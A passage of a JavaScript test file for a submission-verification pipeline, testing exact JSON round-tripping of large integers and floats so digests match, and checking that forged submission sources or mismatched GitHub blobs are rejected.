  assert.ok(stringifyExact(parseExact('["a \\" 123456789012345678901 b"]')).includes('a \\" 123456789012345678901 b'), 'a number inside a string is not touched');
  assert.deepEqual([...exact.a.slice(0, 3), ...exact.a.slice(4, 7)], [...plain.a.slice(0, 3), ...plain.a.slice(4, 7)]);
  assert.equal(exact.n, plain.n); assert.equal(exact.f, plain.f);
});

// A ForShor-Rust record is sealed over Python's canonical JSON, where an integral float is "97740583.0" (PR 434's bills: a PTP band's
// T). JSON.parse + JSON.stringify wrote it back as 97740583, Python then read an int, and the publisher refused the record ("verification
// seal digest mismatch"). Every number JSON.stringify would spell differently is written back verbatim.
test('an integral float or an exponent-form number in a verification record is written back verbatim', () => {
  const text = '{"bills":[{"T":97740583.0,"Q":6362,"eps":1e-2,"x":-3.0E5,"y":0.5,"z":2.50}],"n":12345678901234567890123}';
  assert.equal(stringifyExact(parseExact(text)), text);
  assert.notEqual(JSON.stringify(JSON.parse(text)), text, 'control: the plain round trip changes it');
  assert.equal(parseExact(text).bills[0].Q, 6362);
  assert.equal(parseExact(text).bills[0].y, 0.5);
});

// A real verification record (scripts/tests/large_integer_tree_verification.json: its printed tree and digest, as the verifier wrote them).
// The synthetic test above holds one made-up integer; this one holds the integers a real tree printed, through the same read and write,
// and scripts/ci/test_exact_json_record.py recomputes the digest of what is written here.
const LARGE_INTEGER_RECORD = path.join(__dirname, 'tests', 'large_integer_tree_verification.json');

test('a verification record with integers above 2^53 survives the exact read and write byte for byte', () => {
  const text = fs.readFileSync(LARGE_INTEGER_RECORD, 'utf8').replace(/\n$/, '');
  assert.ok(text.includes(BIG), 'the fixture carries the 70-digit point');
  assert.equal(stringifyExact(parseExact(text)), text, 'the whole record is written back as it was read');
  assert.notEqual(JSON.stringify(JSON.parse(text)), text, 'control: JSON.parse + JSON.stringify (the defect) does change it');
  assert.ok(/e\+69/.test(JSON.stringify(JSON.parse(text))), 'control: ... into exponent form');
});

test('prepare writes the printed tree of PR 243 back with every integer exact', () => fixture(async f => {
  const exact = parseExact(fs.readFileSync(LARGE_INTEGER_RECORD, 'utf8'));
  const rawText = stringifyExact(exact.printed.raw);                              // the printed tree as the verifier wrote it
  assert.ok(rawText.includes(BIG));
  asTreeRecord(f.verification); f.verification.printed = { raw: '__RAW243__' };
  fs.writeFileSync('artifacts/verification.json', JSON.stringify(f.verification).replace('"__RAW243__"', rawText));
  await policy.prepare(f.input);
  const written = fs.readFileSync('artifacts/verification.json', 'utf8');
  assert.ok(written.includes(`"printed":{"raw":${rawText}}`), 'the printed tree is byte for byte what the verifier wrote');
  assert.ok(!/e\+\d/.test(written), 'no integer was rewritten in exponent form');
}));

test('ForShor-Rust policy publication binds Submission/policy.json, optional summary.tex, and GitHub author', () => fixture(async f => {
  const jsonSrc = '{"schema":"forshor-rust.submission/v1","board":"pp","request":{"mode":"PhaseProduct","bands":[]},"submitted":{}}\n';
  const sumSrc = '\\section{Summary} Rust verification.\n';
  const rustVer = {
    schema: 'forshor.rust-policy-verification/v1',
    login: 'contributor',
    digest: 'd'.repeat(64),
    sourceFormat: 'policy.json',
    sourceText: jsonSrc,
    sourceSha256: hash(jsonSrc),
    summarySource: sumSrc,
    summarySha256: hash(sumSrc),
    summaryBytes: Buffer.byteLength(sumSrc, 'utf8'),
  };
  fs.writeFileSync('artifacts/verification.json', JSON.stringify(rustVer));
  f.input.result = { kind: 'rust-policy', challenge: 'forshor-rust-policy', policy: { digest: rustVer.digest } };
  f.input.github.rest.pulls.listFiles = async () => [
    { filename: 'Submission/policy.json', status: 'modified' },
    { filename: 'Submission/summary.tex', status: 'added' },
  ];
  f.input.github.rest.repos.getContent = async p => {
    if (p.path === 'Submission/summary.tex') {
      return { data: { type: 'file', encoding: 'base64', content: Buffer.from(sumSrc).toString('base64') } };
    }
    return { data: { type: 'file', encoding: 'base64', content: Buffer.from(jsonSrc).toString('base64') } };
  };
  await policy.prepare(f.input);
  assert.equal(f.outputs.kind, 'rust-policy');
  const metadata = JSON.parse(fs.readFileSync('evaluation-metadata.json', 'utf8'));
  assert.equal(metadata.kind, 'rust-policy');
  assert.equal(metadata.githubLogin, 'contributor');
  assert.equal(metadata.policyDigest, rustVer.digest);

  // Forged sourceText is rejected
  fs.writeFileSync('artifacts/verification.json', JSON.stringify({ ...rustVer, sourceText: jsonSrc + ' ' }));
  await assert.rejects(policy.prepare(f.input), /does not match the GitHub author and exact submitted source/);
}));

test('a Submission/policy.json above 1 MB is read from the exact blob GitHub identified', () => fixture(async f => {
  const jsonSrc = `{"schema":"forshor-rust.submission/v1","board":"pp","pad":"${'x'.repeat(1_100_000)}"}\n`;
  const bytes = Buffer.from(jsonSrc);
  const blobSha = createHash('sha1').update(`blob ${bytes.length}\0`).update(bytes).digest('hex');
  const rustVer = { schema: 'forshor.rust-policy-verification/v1', login: 'contributor', digest: 'd'.repeat(64),
    sourceFormat: 'policy.json', sourceText: jsonSrc, sourceSha256: hash(jsonSrc) };
  fs.writeFileSync('artifacts/verification.json', JSON.stringify(rustVer));
  f.input.result = { kind: 'rust-policy', challenge: 'forshor-rust-policy', policy: { digest: rustVer.digest } };
  f.input.github.rest.pulls.listFiles = async () => [{ filename: 'Submission/policy.json', status: 'modified' }];
  f.input.github.rest.repos.getContent = async p => {
    if (p.path === 'Submission/summary.tex') throw Object.assign(new Error('Not Found'), { status: 404 });
    return { data: { type: 'file', encoding: 'none', content: '', size: bytes.length, sha: blobSha } };
  };
  let blob = bytes;
  f.input.github.rest.git = { getBlob: async p => {
    assert.equal(p.file_sha, blobSha);
    return { data: { encoding: 'base64', content: blob.toString('base64') } };
  } };
  await policy.prepare(f.input);
  assert.equal(JSON.parse(fs.readFileSync('evaluation-metadata.json', 'utf8')).kind, 'rust-policy');
  blob = Buffer.from(jsonSrc.replace('xx', 'xy'));
  await assert.rejects(policy.prepare(f.input), /Source blob identity mismatch/);
}));
